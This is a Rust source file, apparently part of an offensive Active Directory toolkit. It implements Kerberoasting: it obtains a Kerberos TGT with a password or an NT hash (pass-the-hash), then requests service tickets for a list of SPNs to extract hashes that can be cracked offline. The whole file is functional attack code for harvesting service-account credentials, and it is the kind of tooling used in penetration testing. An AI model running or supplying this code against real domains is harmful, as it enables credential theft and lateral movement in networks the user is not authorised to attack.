use super::*;

//
// TGS-REQ Kerberoasting (creds required)
//

/// Perform native Kerberoasting: request TGS for each SPN and extract crackable hashes.
/// The secret variant selects password or PTH mode without a string prefix.
pub async fn kerberoast(
    dc: &str,
    port: u16,
    domain: &str,
    username: &str,
    secret: crate::creds::CredentialSecret<'_>,
    spns: &[(&str, &str)], // (spn, service_account_name)
) -> Vec<Result<TgsHash>> {
    // Step 1: get TGT via AS-REQ (password or PTH via NT hash)
    let tgt_result = match secret {
        crate::creds::CredentialSecret::NtHash(hash) => {
            get_tgt_pth(dc, port, domain, username, hash).await
        }
        crate::creds::CredentialSecret::Password(password) => {
            get_tgt(dc, port, domain, username, password).await
        }
    };
    let (tgt, session_key, session_etype) = match tgt_result {
        Ok(t) => t,
        Err(e) => {
            // Return same error for all SPNs
            return spns
                .iter()
                .map(|_| Err(anyhow!("TGT acquisition failed: {}", e)))
                .collect();
        }
    };

    let mut results = Vec::new();
    for (spn, service_account) in spns {
        let r = request_tgs(
            dc,
            port,
            domain,
            username,
            spn,
            service_account,
            &tgt,
            &session_key,
            session_etype,
        )
        .await;
        results.push(r);
    }
    // Zeroize TGT session key after all TGS requests are done
    let mut sk_zero = session_key;
    sk_zero.zeroize();
    results
}
